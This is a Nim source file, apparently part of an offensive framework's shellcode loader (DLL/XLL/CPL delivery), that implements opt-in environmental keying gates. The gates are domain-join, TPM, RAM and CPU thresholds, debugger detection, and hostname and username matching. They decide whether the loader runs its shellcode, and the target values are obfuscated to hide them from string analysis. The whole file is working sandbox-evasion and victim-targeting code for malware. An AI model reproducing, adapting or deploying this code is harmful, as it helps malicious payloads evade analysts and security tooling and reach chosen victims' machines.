## gates.nim — environmental keying gates for the shellcode loader (DLL/XLL/CPL).
##
## WINDOWS-authoritative, host = all-skipped. This is the Nim-side mirror of the
## Go engine in pkg/evasion/keying.go: execution proceeds only when EVERY enabled
## gate PASSES; a gate that cannot be evaluated on the current platform is
## SKIPPED, never failed closed ("absence of evidence is not evidence of
## absence"). The loader calls gatesPass() before it ever touches the shellcode,
## so a sample detonated in an unintended environment simply returns and exits.
##
## Every gate is OPT-IN via a compile-time define; the default build enables none
## of them (gatesPass() == true). The driver (controller/buildengine.go) threads
## the operator's Evasion-Builder choices through as -d: flags:
##
##   -d:gateDomainJoined        host must be joined to an AD/enterprise domain
##                              (NetGetJoinInformation → NetSetupDomainName,
##                              exact pkg/evasion/keying_windows.go:23 semantics)
##   -d:gateTpm                 a TPM must be present (Tbsi_GetDeviceInfo via
##                              tbs.dll). HONEST: a vTPM in a modern analyst VM
##                              satisfies this — it raises the bar, not a wall.
##   -d:gateMinRamMb:N          >= N MB physical RAM (GlobalMemoryStatusEx)
##   -d:gateMinCpus:N           >= N logical CPUs (GetSystemInfo)
##   -d:gateAbortIfDebugged     bail if a debugger/tracer is attached
##                              (IsDebuggerPresent + CheckRemoteDebuggerPresent)
##   -d:gateHostname:<name>     short hostname must match (case-insensitive)
##   -d:gateUsername:<name>     current user must match (case-insensitive)
##
## HONESTY: compile-/export-verified on this darwin build host (no Windows PE can
## run here, Wine unavailable) — NOT detonated. The semantics are ported 1:1 from
## the Go engine, which IS e2e-verified (docs/E2E_TESTLOG.md, keying on real
## Windows/Linux VMs). The TPM gate is new (no in-tree precedent) and is honest
## about vTPM; see loader/sc/README.md.

import std/strutils
import ../nim/strobf   ## obf() — hide the baked keying values from `strings` (-d:strobf)

const
  gateDomainJoined {.booldefine.}   = false
  gateTpm {.booldefine.}            = false
  gateMinRamMb {.intdefine.}        = 0
  gateMinCpus {.intdefine.}         = 0
  gateAbortIfDebugged {.booldefine.} = false
  gateHostname {.strdefine.}        = ""
  gateUsername {.strdefine.}        = ""

when defined(windows):
  type
    GateVote = enum gvPass, gvFail, gvSkip

    # Imported with the real windows.h layout so mingw supplies the correct
    # struct size/offsets (same discipline as winexec.nim's STARTUPINFOA).
    MEMORYSTATUSEX {.importc: "MEMORYSTATUSEX", header: "<windows.h>", bycopy.} = object
      dwLength: uint32
      dwMemoryLoad: uint32
      ullTotalPhys: uint64
    SYSTEM_INFO {.importc: "SYSTEM_INFO", header: "<windows.h>", bycopy.} = object
      dwNumberOfProcessors: uint32

  proc GetCurrentProcess(): pointer {.importc, stdcall, header: "<windows.h>".}
  proc IsDebuggerPresent(): int32 {.importc, stdcall, header: "<windows.h>".}
  proc CheckRemoteDebuggerPresent(h: pointer, present: ptr int32): int32
    {.importc, stdcall, header: "<windows.h>".}
  proc GlobalMemoryStatusEx(buf: ptr MEMORYSTATUSEX): int32
    {.importc, stdcall, header: "<windows.h>".}
  proc GetSystemInfo(si: ptr SYSTEM_INFO) {.importc, stdcall, header: "<windows.h>".}
  # DWORD* params are `unsigned long*` under LLP64 → ptr culong (camouflage.nim lesson).
  proc GetComputerNameA(buf: cstring, size: ptr culong): int32
    {.importc, stdcall, header: "<windows.h>".}
  proc GetUserNameA(buf: cstring, size: ptr culong): int32
    {.importc, stdcall, header: "<windows.h>".}
  proc LoadLibraryA(name: cstring): pointer {.importc, stdcall, header: "<windows.h>".}
  proc GetProcAddress(h: pointer, name: cstring): pointer
    {.importc, stdcall, header: "<windows.h>".}

  proc shortLower(h: string): string =
    ## Strip any DNS domain and lowercase, so "HOST.corp.local" == "host"
    ## (mirrors keying.go shortHost + EqualFold).
    let dot = h.find('.')
    result = (if dot >= 0: h[0 ..< dot] else: h).toLowerAscii

  proc hostName(): string =
    var buf = newString(256)
    var n: culong = 256
    if GetComputerNameA(cstring(buf), addr n) != 0:
      buf.setLen(int(n))
      return buf
    ""

  proc userName(): string =
    var buf = newString(256)
    var n: culong = 256
    if GetUserNameA(cstring(buf), addr n) != 0:
      # GetUserName writes n INCLUDING the NUL terminator.
      buf.setLen(if n > 0: int(n) - 1 else: 0)
      return buf
    ""

  proc voteHostname(): GateVote =
    when gateHostname.len == 0:
      gvSkip
    else:
      # obf() keeps the baked target hostname out of `strings` under -d:strobf;
      # the length guard above is compile-time so the literal is never referenced raw.
      if shortLower(hostName()) == shortLower(obf(gateHostname)): gvPass else: gvFail

  proc voteUsername(): GateVote =
    when gateUsername.len == 0:
      gvSkip
    else:
      if userName().toLowerAscii == obf(gateUsername).toLowerAscii: gvPass else: gvFail

  proc voteCpus(): GateVote =
    when gateMinCpus <= 0:
      gvSkip
    else:
      var si: SYSTEM_INFO
      GetSystemInfo(addr si)
      if int(si.dwNumberOfProcessors) >= gateMinCpus: gvPass else: gvFail

  proc voteRam(): GateVote =
    when gateMinRamMb <= 0:
      gvSkip
    else:
      var ms: MEMORYSTATUSEX
      zeroMem(addr ms, sizeof(MEMORYSTATUSEX))
      ms.dwLength = uint32(sizeof(MEMORYSTATUSEX))
      if GlobalMemoryStatusEx(addr ms) == 0:
        return gvSkip   # couldn't read — don't fail closed on an unknowable
      let mb = int(ms.ullTotalPhys div (1024'u64 * 1024'u64))
      if mb >= gateMinRamMb: gvPass else: gvFail

  proc voteDebugger(): GateVote =
    when not gateAbortIfDebugged:
      gvSkip
    else:
      if IsDebuggerPresent() != 0:
        return gvFail
      var present: int32 = 0
      if CheckRemoteDebuggerPresent(GetCurrentProcess(), addr present) != 0 and present != 0:
        return gvFail
      gvPass

  proc voteDomain(): GateVote =
    when not gateDomainJoined:
      gvSkip
    else:
      # Resolve netapi32 dynamically so a host where it is absent is SKIPPED, not
      # a hard loader abort. On Windows this is authoritative (keying.go contract).
      type
        NetGetJoinInfoFn = proc(server: pointer, name: ptr pointer,
                                bufType: ptr uint32): uint32 {.stdcall.}
        NetApiBufferFreeFn = proc(buf: pointer): uint32 {.stdcall.}
      const NetSetupDomainName = 3'u32   # NETSETUP_JOIN_STATUS value for AD join
      let h = LoadLibraryA("netapi32.dll")
      if h == nil: return gvSkip
      let pGet = GetProcAddress(h, "NetGetJoinInformation")
      let pFree = GetProcAddress(h, "NetApiBufferFree")
      if pGet == nil: return gvSkip
      let getJoin = cast[NetGetJoinInfoFn](pGet)
      var namePtr: pointer = nil
      var bufType: uint32 = 0
      let rc = getJoin(nil, addr namePtr, addr bufType)
      if namePtr != nil and pFree != nil:
        discard cast[NetApiBufferFreeFn](pFree)(namePtr)
      if rc != 0: return gvSkip   # NERR != success → can't trust bufType → skip
      if bufType == NetSetupDomainName: gvPass else: gvFail

  proc voteTpm(): GateVote =
    when not gateTpm:
      gvSkip
    else:
      # tbs.dll + Tbsi_GetDeviceInfo. Absent/unresolvable (e.g. TPM service off) →
      # SKIP, not fail. Present (incl. a vTPM) → PASS. See README honesty note.
      type
        TbsDeviceInfo {.bycopy.} = object
          structVersion: uint32
          tpmVersion: uint32
          tpmInterfaceType: uint32
          tpmImpRevision: uint32
        TbsiGetDeviceInfoFn = proc(size: uint32, info: pointer): uint32 {.stdcall.}
      let h = LoadLibraryA("tbs.dll")
      if h == nil: return gvSkip
      let p = GetProcAddress(h, "Tbsi_GetDeviceInfo")
      if p == nil: return gvSkip
      var info: TbsDeviceInfo
      zeroMem(addr info, sizeof(TbsDeviceInfo))
      let rc = cast[TbsiGetDeviceInfoFn](p)(uint32(sizeof(TbsDeviceInfo)), addr info)
      if rc == 0: gvPass else: gvFail   # TBS_SUCCESS == 0

  proc gatesPass*(): bool =
    ## Evaluate every gate. False iff a determinable gate actively FAILS; skipped
    ## gates never veto. Order mirrors keying.go for auditability.
    for v in [voteHostname(), voteUsername(), voteDomain(), voteTpm(),
              voteCpus(), voteRam(), voteDebugger()]:
      if v == gvFail:
        return false
    true

else:
  proc gatesPass*(): bool =
    ## Non-Windows host (smoke build): no gate is evaluable → nothing vetoes.
    true
